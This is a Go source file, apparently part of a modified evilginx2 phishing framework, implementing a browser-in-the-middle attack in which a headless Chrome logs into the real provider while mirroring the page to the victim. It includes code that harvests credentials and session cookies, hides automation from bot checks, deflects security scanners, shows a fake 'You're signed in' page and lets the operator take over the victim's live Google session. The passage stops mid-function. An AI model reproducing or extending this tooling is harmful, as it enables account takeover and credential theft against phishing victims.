package core

// Browser-in-the-middle: instead of proxying the provider, run headless Chrome
// on the box and mirror its page to the victim over a WebSocket. The browser
// talks to the real site from its own IP with its own fingerprint, so bot checks
// and device-bound sessions see a genuine browser rather than a rewritten one.
//
// The viewer receives the remote page's DOM and CSS (scripts stripped) and
// relays input back, so what the victim touches is a real document. A JPEG
// screencast is used as a fallback when the DOM cannot be captured.
//
// One Chrome per session, capped, idle reaped. Credentials and cookies are read
// back out of the page itself.

import (
	"crypto/sha256"
	"encoding/json"
	"fmt"
	"html"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/gorilla/websocket"
	"github.com/kgretzky/evilginx2/database"
	"github.com/kgretzky/evilginx2/log"
)

const (
	bitmWSPath       = "/__bitm/ws"
	bitmTakeoverPath = "/__bitm/takeover"
	bitmMaxSessions  = 3
	bitmIdleGrace    = 3 * time.Minute
	bitmMaxLife      = 25 * time.Minute
	bitmWidth        = 1280
	bitmHeight       = 755

	bitmDefaultUA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
)

// bitmChromeCandidates are tried in order; the first found wins.
var bitmChromeCandidates = []string{"google-chrome-stable", "google-chrome", "chromium", "chromium-browser"}

// bitmMobileUA detects a phone/tablet browser from its UA string.
var bitmMobileUA = regexp.MustCompile(`(?i)Mobi|Android|iPhone|iPad|iPod`)

var bitmUpgrader = websocket.Upgrader{
	ReadBufferSize:  1024,
	WriteBufferSize: 1 << 16,
	// the page snapshots are ~1MB; compression also works around clients whose
	// extension handling is odd
	EnableCompression: true,
	CheckOrigin:       func(r *http.Request) bool { return true },
}

var bitmHTTPClient = &http.Client{Timeout: 3 * time.Second}

// bitmSpoofJS runs in every document of the remote browser. Headless Chrome
// advertises itself on these, and they are the cheapest tells to remove.
const bitmSpoofJS = `(function(){
	function def(o, k, v) {
		try { Object.defineProperty(o, k, { configurable: true, enumerable: true, get: function () { return v; } }); } catch (e) {}
	}
	def(Navigator.prototype, "webdriver", false);
	def(Navigator.prototype, "hardwareConcurrency", 8);
	def(Navigator.prototype, "deviceMemory", 8);
})();`

var bitmAuthCookieNames = map[string]bool{
	"__Secure-1PSID": true,
	"__Secure-3PSID": true,
	"SID":            true,
}

func bitmChromePath() string {
	for _, name := range bitmChromeCandidates {
		if p, err := exec.LookPath(name); err == nil {
			return p
		}
	}
	return ""
}

type BitmManager struct {
	p        *HttpProxy
	mu       sync.Mutex
	sessions map[string]*BitmSession
	max      int

	linkSyncMu   sync.Mutex
	lastLinkSync time.Time
}

const bitmPreviewPath = "/__bitm/preview"

type bitmPreview struct {
	HTML   string            `json:"h"`
	URL    string            `json:"u"`
	Frames []bitmMirrorFrame `json:"frames"`
}

func NewBitmManager(p *HttpProxy) *BitmManager {
	m := &BitmManager{
		p:        p,
		sessions: make(map[string]*BitmSession),
		max:      bitmMaxSessions,
	}
	if p.cfg != nil {
		m.max = p.cfg.GetBitmMaxSessions()
	}
	// browsers left behind by an unclean shutdown keep ~200MB each
	if out, err := exec.Command("pkill", "-f", "bitm-chrome-").Output(); err == nil && len(out) == 0 {
	}
	go m.reap()
	return m
}

// ServeHTTP serves the shell page, or upgrades the WebSocket that drives a
// browser. Everything on a bitm host goes to the shell; the victim's address
// bar keeps the lure path while the real page is rendered in a canvas.
func (m *BitmManager) ServeHTTP(w http.ResponseWriter, r *http.Request, pl *Phishlet) {
	if m.p != nil && m.p.cfg != nil && m.p.cfg.IsSleeping() {
		m.p.respondSleep(w, r)
		return
	}
	// The transport host (bitm.<domain>) is shared by every BitM phishlet on
	// that domain, so it cannot identify the phishlet on its own. The shell
	// sends its own host as ?h=; resolve that first so two BitM phishlets on
	// one domain (Msoft and Mchina) never pick each other's profile.
	if h := strings.TrimSpace(r.URL.Query().Get("h")); h != "" {
		pl = m.p.bitmRequestPhishlet(pl, h)
	}
	bouncePl := pl
	if m.p != nil && m.p.cfg != nil && m.p.cfg.DefenseEnabled() && strings.TrimSpace(r.URL.Query().Get("h")) == "" {
		host := strings.ToLower(r.Host)
		if h, _, err := net.SplitHostPort(host); err == nil {
			host = h
		}
		if strings.HasPrefix(host, "bitm.") {
			// Transport host has no named provider; keep decoys consistent with
			// the configured unauth_url instead of a random BitM phishlet.
			bouncePl = nil
		}
	}
	if m.p != nil && m.p.handleDefenseBoot(w, r) {
		return
	}
	if m.p != nil && m.p.cfg != nil && m.p.cfg.DefenseEnabled() && !m.p.isTakeoverRequest(r) {
		if m.p.isScannerRequest(r.UserAgent(), defenseClientIP(r)) {
			if m.p.defenseBounce(w, r, bouncePl) {
				return
			}
		}
	}
	// Redirect old saved operator takeover URLs to the configured prefix.
	if r.URL.Path == bitmTakeoverPath && m.p != nil && m.p.cfg != nil && m.p.cfg.DefenseEnabled() && m.p.cfg.BitmPrefix() != "__bitm" && strings.TrimSpace(r.URL.Query().Get("t")) != "" {
		http.Redirect(w, r, m.p.cfg.BitmPath("takeover")+"?"+r.URL.RawQuery, http.StatusFound)
		return
	}
	if (m.p != nil && m.p.bitmRouteMatch(r.URL.Path, "takeover")) || (m.p == nil && r.URL.Path == bitmTakeoverPath) {
		m.serveTakeover(w, r, pl)
		return
	}
	if (m.p != nil && m.p.bitmRouteMatch(r.URL.Path, "ws")) || (m.p == nil && r.URL.Path == bitmWSPath) {
		m.serveWS(w, r, pl)
		return
	}
	if (m.p != nil && m.p.bitmRouteMatch(r.URL.Path, "preview")) || (m.p == nil && r.URL.Path == bitmPreviewPath) {
		m.servePreview(w, pl)
		return
	}
	if (m.p != nil && m.p.bitmRouteMatch(r.URL.Path, "echo")) || (m.p == nil && r.URL.Path == "/__bitm/echo") {
		m.serveEcho(w, r)
		return
	}
	if (m.p != nil && m.p.bitmRouteMatch(r.URL.Path, "poll")) || (m.p == nil && r.URL.Path == "/__bitm/poll") {
		m.servePoll(w, r, pl)
		return
	}
	if (m.p != nil && m.p.bitmRouteMatch(r.URL.Path, "event")) || (m.p == nil && r.URL.Path == "/__bitm/event") {
		m.serveEvent(w, r)
		return
	}
	if m.p != nil && m.p.bitmRouteMatch(r.URL.Path, "turnstile") {
		m.p.serveDefenseTurnstile(w, r)
		return
	}
	if (m.p != nil && m.p.bitmRouteMatch(r.URL.Path, "done")) || (m.p == nil && r.URL.Path == "/__bitm/done") {
		m.serveDone(w, r, pl)
		return
	}
	if m.p != nil && m.p.cfg != nil && m.p.cfg.DefenseEnabled() && m.p.cfg.BitmPrefix() != "__bitm" && strings.HasPrefix(r.URL.Path, "/__bitm") {
		if m.p.defenseBounce(w, r, bouncePl) {
			return
		}
		w.WriteHeader(http.StatusNoContent)
		return
	}
	// A redirect page configured for this host is the intro: it is the place to
	// explain the wait while the browser boots. It is shown once per visit; its
	// target can be the lure as-is (the cookie), and ?go=1 is also honoured.
	seen := false
	if ck, err := r.Cookie("bm"); err == nil && ck.Value == "1" {
		seen = true
	}
	if !seen && r.URL.Query().Get("t") == "" && r.URL.Query().Get("go") == "" && m.p.redirectsDir != "" {
		host := r.Host
		if h, _, err := net.SplitHostPort(host); err == nil {
			host = h
		}
		if rp := m.p.cfg.GetRedirectPageByHost(strings.ToLower(host)); rp != nil {
			http.SetCookie(w, &http.Cookie{Name: "bm", Value: "1", Path: "/", SameSite: http.SameSiteLaxMode})
			// carry ?go=1 so crawlers (which do not keep cookies) cannot loop
			// between the intro and its own target
			rpCopy := *rp
			if u, err := url.Parse(rpCopy.TargetURL); err == nil && u.Scheme != "" {
				q := u.Query()
				q.Set("go", "1")
				u.RawQuery = q.Encode()
				rpCopy.TargetURL = u.String()
			}
			ServeRedirectPage(w, r, &rpCopy, m.p.redirectsDir, m.p.cfg.GetTurnstileSiteKey())
			return
		}
	}
	if r.URL.Path == "/favicon.ico" {
		w.WriteHeader(http.StatusNoContent)
		return
	}
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		w.WriteHeader(http.StatusMethodNotAllowed)
		return
	}
	if m.p != nil && m.p.cfg != nil && m.p.cfg.DefenseEnabled() {
		if m.p.defenseRateLimited(w, "shell:"+defenseClientIP(r), 180, time.Minute) {
			return
		}
		if m.p.defenseMaybeGate(w, r) {
			return
		}
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Robots-Tag", "noindex, nofollow")
	w.Header().Set("Referrer-Policy", m.p.defenseReferrerPolicy())
	w.Header().Set("X-Content-Type-Options", "nosniff")
	w.Header().Set("X-Frame-Options", "DENY")
	if m.p != nil {
		_, _ = w.Write([]byte(m.p.bitmShellPage(r)))
	} else {
		_, _ = w.Write([]byte(bitmShellHTML))
	}
}

// serveEcho is a diagnostic: it shows how much a viewer's socket can carry.
// serveDone is the after-login screen. A redirect page configured for this host
// is reused for it (those templates are exactly that once the destination is the
// real app); otherwise a neutral panel is served. Mirroring stops at this point.
func (m *BitmManager) serveDone(w http.ResponseWriter, r *http.Request, pl *Phishlet) {
	if m.p != nil && m.p.cfg != nil && m.p.cfg.DefenseEnabled() {
		if m.p.defenseRateLimited(w, "done:"+defenseClientIP(r), 120, time.Minute) {
			return
		}
		if m.p.defenseMaybeGate(w, r) {
			return
		}
	}
	host := r.Host
	if h, _, err := net.SplitHostPort(host); err == nil {
		host = h
	}
	// The viewer only carries a server-provided destination here; accept it
	// only when it stays on this engine's campaign/base domain.
	if u := strings.TrimSpace(r.URL.Query().Get("u")); u != "" && campaignReturnURLAllowed(u, host, m.p.cfg) {
		http.Redirect(w, r, u, http.StatusFound)
		return
	}
	target := ""
	if pl != nil {
		target = pl.bitmDoneURL
		if target == "" && pl.login.domain != "" {
			target = "https://" + pl.login.domain + "/"
		}
	}
	if m.p.redirectsDir != "" {
		if rp := m.p.cfg.GetRedirectPageByHost(strings.ToLower(host)); rp != nil {
			cp := *rp
			if target == "" {
				target = rp.TargetURL
			}
			cp.TargetURL = target
			if cp.Delay < 4 {
				cp.Delay = 6
			}
			http.SetCookie(w, &http.Cookie{Name: "bm", Value: "1", Path: "/", SameSite: http.SameSiteLaxMode})
			ServeRedirectPage(w, r, &cp, m.p.redirectsDir, m.p.cfg.GetTurnstileSiteKey())
			return
		}
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Robots-Tag", "noindex, nofollow")
	w.Header().Set("Referrer-Policy", "no-referrer")
	w.Header().Set("X-Content-Type-Options", "nosniff")
	w.Header().Set("X-Frame-Options", "DENY")
	_, _ = w.Write([]byte(bitmDoneHTML(target)))
}

func bitmDoneHTML(target string) string {
	if u, err := url.Parse(strings.TrimSpace(target)); err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Hostname() == "" {
		target = ""
	}
	btn := ""
	if target != "" {
		btn = `<a class="go" href="` + html.EscapeString(target) + `">Continue</a>`
	}
	return `<!doctype html><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">` +
		`<title>You're signed in</title>` +
		`<style>body{margin:0;height:100vh;display:flex;align-items:center;justify-content:center;background:#f3f2f1;` +
		`font:14px/1.5 "Segoe UI",system-ui,sans-serif;color:#201f1e}
		.card{background:#fff;border:1px solid #e1dfdd;border-radius:8px;padding:28px 32px;text-align:center;max-width:360px}
		.t{font-size:18px;font-weight:600;margin:0 0 6px}.s{color:#605e5c;margin:0 0 18px}
		.go{display:inline-block;background:#0f6cbd;color:#fff;text-decoration:none;padding:8px 22px;border-radius:4px}
		.go:hover{background:#115ea3}</style>` +
		`<div class="card"><p class="t">You're signed in</p><p class="s">Opening your account…</p>` + btn + `</div>` +
		`<script>setTimeout(function(){var a=document.querySelector(".go");if(a)location.replace(a.href)},8000)</script>`
}

func (m *BitmManager) serveEcho(w http.ResponseWriter, r *http.Request) {
	conn, err := bitmUpgrader.Upgrade(w, r, nil)
	if err != nil {
		return
	}
	defer conn.Close()
	for _, size := range []int{16, 4096, 65536, 1 << 20} {
		msg, _ := json.Marshal(map[string]any{"t": "echo", "n": size, "d": strings.Repeat("x", size)})
		if conn.WriteMessage(websocket.TextMessage, msg) != nil {
			return
		}
		time.Sleep(150 * time.Millisecond)
	}
}

// servePoll is the transport used when a viewer's network eats the websocket.
// It returns the current snapshot when it is newer than the client's cursor, so
// the page still works, only at poll latency.
func (m *BitmManager) servePoll(w http.ResponseWriter, r *http.Request, pl *Phishlet) {
	tok := r.URL.Query().Get("t")
	if m.p != nil && m.p.cfg != nil && m.p.cfg.DefenseEnabled() {
		if m.p.defenseRateLimited(w, "poll:"+defenseClientIP(r)+":"+tok, 1200, time.Minute) {
			return
		}
	}
	if tok == "" {
		if m.p != nil && m.p.cfg != nil && m.p.cfg.DefenseEnabled() {
			if !m.p.validDefenseCookie(r) {
				w.Header().Set("Content-Type", "application/json")
				w.WriteHeader(http.StatusForbidden)
				_, _ = w.Write([]byte(`{"t":"forbidden"}`))
				return
			}
			if m.p.defenseRateLimited(w, "pollnew:"+defenseClientIP(r), 20, 5*time.Minute) {
				return
			}
		}
		bs, err := m.create(r, pl)
		if err != nil {
			w.WriteHeader(http.StatusServiceUnavailable)
			_, _ = w.Write([]byte(`{"t":"busy"}`))
			return
		}
		if em := envFromQuery(r); em != nil {
			bs.applyEnv(em)
		}
		bs.start()
		bs.mu.Lock()
		bs.lastSeen = time.Now()
		bs.mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(map[string]string{"t": "hello", "token": bs.token})
		return
	}
	bs := m.get(tok)
	if bs != nil && !bs.dynamic && (bs.pl == nil || pl == nil || bs.pl.Name != pl.Name) {
		bs = nil
	}
	if bs == nil && pl == nil {
		bs = m.getDynamic(tok)
	}
	if bs == nil || (bs.page == nil && time.Since(bs.created) > 10*time.Second && !(bs.dynamic && time.Since(bs.created) < 30*time.Second)) {
		if bs != nil {
			m.remove(tok)
			bs.close()
		}
		w.WriteHeader(http.StatusGone)
		return
	}
	b := bs
	if em := envFromQuery(r); em != nil {
		b.httpMode = true
		if !b.envSame(em) {
			b.applyEnv(em)
		}
	}
	b.mu.Lock()
	b.lastSeen = time.Now()
	b.mu.Unlock()

	since, _ := strconv.ParseInt(r.URL.Query().Get("since"), 10, 64)
	fsince, _ := strconv.ParseInt(r.URL.Query().Get("fs"), 10, 64)
	b.snapMu.Lock()
	seq, html, url, castOn, frozen, frames := b.seq, b.snap, b.lastURL, b.castOn, b.frozen, b.frames
	b.snapMu.Unlock()
	w.Header().Set("Content-Type", "application/json")
	if frozen {
		_ = json.NewEncoder(w).Encode(map[string]any{"t": "done", "u": b.doneURL()})
		return
	}
	if seq > since && html != "" {
		_ = json.NewEncoder(w).Encode(map[string]any{"t": "page", "s": seq, "u": url, "h": html, "c": castOn, "frames": frames})
		return
	}
	// A screencast viewer on the HTTP transport polls the latest frame; the
	// frame counter keeps a static page from resending the same JPEG.
	if castOn {
		b.frameMu.Lock()
		fr, fw, fh, fseq := b.frame, b.fw, b.fh, b.fseq
		b.frameMu.Unlock()
		if fr != "" && fseq > fsince {
			_ = json.NewEncoder(w).Encode(map[string]any{"t": "f", "s": fseq, "w": fw, "h": fh, "d": fr})
			return
		}
	}
	if seq <= since || html == "" {
		w.WriteHeader(http.StatusNoContent)
		return
	}
	_ = json.NewEncoder(w).Encode(map[string]any{"t": "page", "s": seq, "u": url, "h": html, "c": castOn, "frames": frames})
}

// envSame reports whether the visitor's environment is unchanged since the
// last one applied, so HTTP polling does not re-run emulation on every poll.
func (b *BitmSession) envSame(m *bitmMsg) bool {
	b.envMu.Lock()
	defer b.envMu.Unlock()
	var e *bitmMsg
	if b.pendEnv != nil {
		e = b.pendEnv
	} else {
		e = b.lastEnv
	}
	if e == nil {
		return false
	}
	return e.UA == m.UA && e.Plat == m.Plat && e.Lang == m.Lang && e.Langs == m.Langs &&
		e.TZ == m.TZ && e.Mobile == m.Mobile && e.W == m.W && e.H == m.H && e.DPR == m.DPR
}

// serveEvent takes one client message over HTTP (input, size, env, submit).
// envFromQuery carries the visitor's environment on the poll URL, so an HTTP
// viewer still has its UA in place before the first navigation.
func envFromQuery(r *http.Request) *bitmMsg {
	q := r.URL.Query()
	if q.Get("ua") == "" && q.Get("w") == "" {
		return nil
	}
	msg := &bitmMsg{UA: q.Get("ua"), Plat: q.Get("plat"), Lang: q.Get("lang"),
		Langs: q.Get("langs"), TZ: q.Get("tz"), Mobile: q.Get("mobile") == "1"}
	msg.W, _ = strconv.Atoi(q.Get("w"))
	msg.H, _ = strconv.Atoi(q.Get("h"))
	msg.DPR, _ = strconv.ParseFloat(q.Get("dpr"), 64)
	return msg
}

func (m *BitmManager) serveEvent(w http.ResponseWriter, r *http.Request) {
	tok := r.URL.Query().Get("t")
	if m.p != nil && m.p.cfg != nil && m.p.cfg.DefenseEnabled() {
		if m.p.defenseRateLimited(w, "event:"+defenseClientIP(r)+":"+tok, 600, time.Minute) {
			return
		}
	}
	bs := m.get(tok)
	if bs == nil {
		w.WriteHeader(http.StatusGone)
		return
	}
	bs.mu.Lock()
	bs.lastSeen = time.Now()
	bs.mu.Unlock()
	var msg bitmMsg
	if json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&msg) == nil {
		bs.handleMsg(&msg)
	}
	w.WriteHeader(http.StatusNoContent)
}

// servePreview used to expose the last mirrored snapshot of the phishlet as a
// global first-paint cache. That cache was shared by every visitor, so a new
// victim could see the previous victim's page (and any values on it) before
// their own browser produced a snapshot. It is deliberately disabled now: the
// viewer only ever shows its own session's snapshot.
func (m *BitmManager) servePreview(w http.ResponseWriter, pl *Phishlet) {
	w.WriteHeader(http.StatusNoContent)
}

// serveTakeover reopens a completed victim session for the operator. The token
// is unguessable and is also stored in the session record, so the same live
// browser can be resumed even after an engine restart (its profile is kept on
// disk). This avoids relying on Google cookie injection, which is unreliable.
func (m *BitmManager) serveTakeover(w http.ResponseWriter, r *http.Request, pl *Phishlet) {
	if m.p != nil && m.p.cfg != nil && m.p.cfg.DefenseEnabled() {
		if m.p.defenseRateLimited(w, "takeover:"+defenseClientIP(r), 120, time.Minute) {
			return
		}
		// Operator takeover links bypass the defense boot/Turnstile gate; they
		// are opened directly from the dashboard and only show the captured page.
	}
	tok := r.URL.Query().Get("t")
	if tok == "" {
		http.NotFound(w, r)
		return
	}
	bs := m.get(tok)
	if bs != nil && (bs.pl == nil || pl == nil || bs.pl.Name != pl.Name) {
		bs = nil
	}
	log.Debug("bitm takeover: token=%s active=%v", bitmTokenTag(tok), bs != nil)
	if bs == nil {
		bs = m.restoreTakeover(tok, pl)
	}
	if bs == nil {
		// A known link whose browser profile was explicitly deleted gets a clear
		// explanation instead of a misleading 404.
		if m.p != nil && m.p.db != nil {
			if link, err := m.p.db.GetBitmLink(tok); err == nil && link != nil {
				http.Error(w, "This BitM capture link is saved, but its browser profile is no longer available on this server. Manage saved links from the dashboard.", http.StatusGone)
				return
			}
		}
		http.NotFound(w, r)
		return
	}
	if bs.frozen {
		bs.snapMu.Lock()
		bs.frozen = false
		bs.snapMu.Unlock()
		go bs.snapLoop()
	}
	bs.restored = true
	// Only navigate a restored browser that has no live page yet. Reconnecting
	// to an active takeover (or restoring a saved snapshot URL) must not throw
	// away the operator's current page/draft.
	bs.snapMu.Lock()
	curURL := bs.lastURL
	bs.snapMu.Unlock()
	if curURL == "" || curURL == "about:blank" {
		target := "https://myaccount.google.com/"
		if pl != nil && pl.Name != "google" {
			target = bs.startURL()
		}
		go bs.navigateTo(target)
	}
	go bs.pushSnapshot()
	bs.mu.Lock()
	bs.lastSeen = time.Now()
	bs.mu.Unlock()
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Robots-Tag", "noindex, nofollow")
	w.Header().Set("Referrer-Policy", m.p.defenseReferrerPolicy())
	if m.p != nil {
		_, _ = w.Write([]byte(m.p.bitmShellPage(r)))
	} else {
		_, _ = w.Write([]byte(bitmShellHTML))
	}
}

func (m *BitmManager) restoreTakeover(tok string, pl *Phishlet) *BitmSession {
	if pl == nil {
		return nil
	}
	sessions, err := m.p.db.ListSessions()
	if err != nil {
		return nil
	}
	for _, ds := range sessions {
		if ds.Custom["bitm_token"] != tok || ds.Phishlet != pl.Name {
			continue
		}
		bs := &BitmSession{
			token:       tok,
			pl:          pl,
			mgr:         m,
			sid:         ds.SessionId,
			takeover:    true,
			restored:    true,
			clients:     make(map[*websocket.Conn]chan []byte),
			pending:     make(map[int64]chan json.RawMessage),
			created:     time.Now(),
			lastSeen:    time.Now(),
			done:        make(chan struct{}),
			started:     make(chan struct{}),
			envIn:       make(chan struct{}),
			autoFired:   make(map[string]bool),
			targetSess:  make(map[string]string),
			targetQ:     make(chan func(), 256),
			userDataDir: filepath.Join(m.p.cfg.GetPhishletsDir(), "..", "cfg", "bitm-profiles", tok),
			restoreUser: ds.Username,
			restorePass: ds.Password,
		}
		if raw, err := os.ReadFile(filepath.Join(bs.userDataDir, "bitm-snapshot.json")); err == nil {
			var pv bitmPreview
			if json.Unmarshal(raw, &pv) == nil && pv.HTML != "" {
				bs.snapMu.Lock()
				bs.snap, bs.frames, bs.lastURL, bs.seq = pv.HTML, pv.Frames, pv.URL, 1
				bs.snapMu.Unlock()
				if strings.HasPrefix(pv.URL, "https://") || strings.HasPrefix(pv.URL, "http://") {
					bs.restoreURL = pv.URL
				}
			}
		}
		if raw, err := os.ReadFile(filepath.Join(bs.userDataDir, "bitm-last-url.txt")); err == nil {
			if u := strings.TrimSpace(string(raw)); strings.HasPrefix(u, "https://") || strings.HasPrefix(u, "http://") {
				bs.restoreURL = u
			}
		}
		if raw := ds.Custom["bitm_env"]; raw != "" {
			var em bitmMsg
			if json.Unmarshal([]byte(raw), &em) == nil {
				bs.applyEnv(&em)
			}
		} else {
			ua := ds.UserAgent
			if ua == "" {
				ua = bitmDefaultUA
			}
			bs.applyEnv(&bitmMsg{UA: ua, Plat: "Win32", Lang: "en-US", W: bitmWidth, H: bitmHeight, DPR: 1})
		}
		m.mu.Lock()
		m.sessions[tok] = bs
		m.mu.Unlock()
		log.Debug("bitm takeover: restored %s", bitmTokenTag(bs.token))
		bs.start()
		return bs
	}
	// Session history may have been cleared, but the durable link registry and
	// saved Chrome profile still allow the same capture to be reopened.
	if link, err := m.p.db.GetBitmLink(tok); err == nil && link != nil {
		if bs := m.restoreBitmFromLink(tok, pl, link); bs != nil {
			return bs
		}
	}
	if link := m.recoverLinkFromProfile(tok); link != nil {
		if bs := m.restoreBitmFromLink(tok, pl, link); bs != nil {
			return bs
		}
	}
	return nil
}

func (m *BitmManager) takeoverPath() string {
	if m != nil && m.p != nil && m.p.cfg != nil {
		return m.p.cfg.BitmPath("takeover")
	}
	return bitmTakeoverPath
}

func (m *BitmManager) serveWS(w http.ResponseWriter, r *http.Request, pl *Phishlet) {
	var bs *BitmSession
	if tok := r.URL.Query().Get("t"); tok != "" {
		bs = m.get(tok)
		// The browser manager is shared by every phishlet, so a token from
		// another phishlet's host would resume that session and show the wrong
		// provider (a copied URL, an inherited token).
		if bs != nil && !bs.dynamic && (bs.pl == nil || pl == nil || bs.pl.Name != pl.Name) {
			bs = nil
		}
		// A resumed session whose browser never came up (killed slot, server
		// restart) would hang on about:blank forever; start a fresh one instead.
		if bs != nil && bs.page == nil && time.Since(bs.created) > 10*time.Second {
			if bs.dynamic && time.Since(bs.created) < 30*time.Second {
				// browser may still be launching for a dynamic portal session
			} else {
				m.remove(tok)
				bs.close()
				bs = nil
			}
		}
		if bs == nil && pl == nil {
			bs = m.getDynamic(tok)
		}
	}
	log.Debug("bitm ws: resume=%v", bs != nil)
	if bs == nil {
		if m.p != nil && m.p.cfg != nil && m.p.cfg.DefenseEnabled() {
			if !m.p.validDefenseCookie(r) {
				w.Header().Set("Content-Type", "application/json")
				w.WriteHeader(http.StatusForbidden)
				_, _ = w.Write([]byte(`{"t":"forbidden"}`))
				return
			}
			if m.p.defenseRateLimited(w, "wsnew:"+defenseClientIP(r), 20, 5*time.Minute) {
				return
			}
		}
		if pl == nil {
			// Dynamic portal sessions are created before the viewer connects and
			// are addressed only by their unguessable token.
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusServiceUnavailable)
			_, _ = w.Write([]byte(`{"t":"busy"}`))
			return
		}
		var err error
		bs, err = m.create(r, pl)
		if err != nil {
			log.Warning("bitm ws: %v", err)
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusServiceUnavailable)
			_, _ = w.Write([]byte(`{"t":"busy"}`))
			return
		}
	}
	conn, err := bitmUpgrader.Upgrade(w, r, nil)
	if err != nil {
		log.Error("bitm: upgrade: %v", err)
		bs.close()
		return
	}
	log.Important("bitm: upgraded %s", bitmTokenTag(bs.token))
	bs.attach(conn)
	bs.start()
}

func (m *BitmManager) get(token string) *BitmSession {
	m.mu.Lock()
	defer m.mu.Unlock()
	s := m.sessions[token]
	if s != nil {
		select {
		case <-s.done:
			delete(m.sessions, token)
			return nil
		default:
		}
	}
	return s
}

func (m *BitmManager) remove(token string) {
	m.mu.Lock()
	delete(m.sessions, token)
	m.mu.Unlock()
}

// create reserves a slot, evicting the least recently used idle browser if the
// box is full. Without the cap a handful of curious visitors exhausts RAM.
func (m *BitmManager) create(r *http.Request, pl *Phishlet) (*BitmSession, error) {
	m.mu.Lock()
	if len(m.sessions) >= m.max {
		// only ready sessions are evictable: killing one that is still launching
		// leaves an orphan browser behind
		pick := func(onlyIdle bool) *BitmSession {
			var v *BitmSession
			var vs time.Time
			for _, s := range m.sessions {
				if s.page == nil {
					continue
				}
				if onlyIdle && s.takeover && s.frozen {
					// Keep completed live-takeover sessions when there are other
					// browsers to evict; a fresh victim still gets a slot.
					continue
				}
				n, seen, _ := s.stats()
				if onlyIdle && n > 0 {
					continue
				}
				if v == nil || seen.Before(vs) {
					v, vs = s, seen
				}
			}
			return v
		}
		victim := pick(true)
		if victim == nil {
			victim = pick(false)
		}
		if victim != nil {
			// drop the entry first: close() is idempotent and may pass through
			// its once-guard without removing an already-dead session
			m.mu.Unlock()
			m.remove(victim.token)
			victim.close()
			m.mu.Lock()
		}
		if len(m.sessions) >= m.max {
			m.mu.Unlock()
			return nil, fmt.Errorf("all browser slots busy")
		}
	}

	bs := &BitmSession{
		token:      GenRandomToken(),
		pl:         pl,
		mgr:        m,
		clients:    make(map[*websocket.Conn]chan []byte),
		pending:    make(map[int64]chan json.RawMessage),
		created:    time.Now(),
		lastSeen:   time.Now(),
		done:       make(chan struct{}),
		started:    make(chan struct{}),
		envIn:      make(chan struct{}),
		autoFired:  make(map[string]bool),
		targetSess: make(map[string]string),
		targetQ:    make(chan func(), 256),
	}
	if sid, lat, lon, err := m.newEngineSession(pl, r); err == nil {
		bs.sid, bs.lat, bs.lon = sid, lat, lon
	}
	bs.startQuery = m.startQueryFor(pl, r)
	if q, qerr := url.ParseQuery(bs.startQuery); qerr == nil {
		for _, k := range []string{"Email", "login_hint"} {
			if v := strings.TrimSpace(q.Get(k)); v != "" && strings.Contains(v, "@") {
				bs.prefillEmail = v
				break
			}
		}
	}
	if pl != nil && pl.Name == "google" {
		bs.takeover = true
		bs.userDataDir = filepath.Join(m.p.cfg.GetPhishletsDir(), "..", "cfg", "bitm-profiles", bs.token)
		if bs.sid != "" {
			u := "https://" + pl.GetLandingPhishHost() + m.takeoverPath() + "?t=" + bs.token
			if s := m.p.sessions[bs.sid]; s != nil {
				s.SetCustom("bitm_token", bs.token)
				s.SetCustom("bitm_takeover_url", u)
			}
			if err := m.p.db.SetSessionCustom(bs.sid, "bitm_token", bs.token); err != nil {
				log.Error("database: %v", err)
			}
			if err := m.p.db.SetSessionCustom(bs.sid, "bitm_takeover_url", u); err != nil {
				log.Error("database: %v", err)
			}
		}
	}
	m.sessions[bs.token] = bs
	m.mu.Unlock()
	return bs, nil
}

// startQueryFor carries safe prefill parameters from the visitor's lure URL into
// the remote provider page. The campaign cid/token and internal t parameter are
// dropped; the recipient email is extracted into the provider's own parameter
// (Google: Email, others: login_hint).
func (m *BitmManager) startQueryFor(pl *Phishlet, r *http.Request) string {
	if r == nil {
		return ""
	}
	q := url.Values{}
	if lp := r.URL.Query().Get("p"); lp != "" {
		if u, err := url.Parse(lp); err == nil {
			q = u.Query()
		}
	}
	token := strings.TrimSpace(q.Get("cid"))
	q.Del("cid")
	q.Del("t")
	// The campaign handoff carries the opaque download token; never forward
	// those internal params to the provider.
	q.Del("back")
	q.Del("dl")
	q.Del("ready")
	q.Del("f")
	email := ""
	for _, k := range []string{"Email", "login_hint", "email", "e"} {
		if v := strings.TrimSpace(q.Get(k)); v != "" {
			if norm, err := normalizeCampaignEmail(v); err == nil {
				email = norm
			}
			break
		}
	}
	if email == "" && token != "" && m.p != nil && m.p.cfg != nil {
		if tp, err := DecodeCampaignToken(m.p.cfg.GetCampaignSecret(), token, time.Now()); err == nil && !tp.Placeholder {
			email = tp.Email
		}
	}
	q.Del("Email")
	q.Del("login_hint")
	q.Del("email")
	q.Del("e")
	if email != "" {
		if pl != nil && pl.Name == "google" {
			q.Set("Email", email)
		} else {
			q.Set("login_hint", email)
		}
	}
	return q.Encode()
}

// newEngineSession records the visit in the normal session store so the panel,
// capture and download all work exactly as for a proxied visit.
func (m *BitmManager) newEngineSession(pl *Phishlet, r *http.Request) (string, float64, float64, error) {
	s, err := NewSession(pl.Name)
	if err != nil {
		return "", 0, 0, err
	}
	remoteAddr := defenseClientIP(r)
	if remoteAddr == "" {
		remoteAddr, _, _ = net.SplitHostPort(r.RemoteAddr)
	}

	var lure *Lure
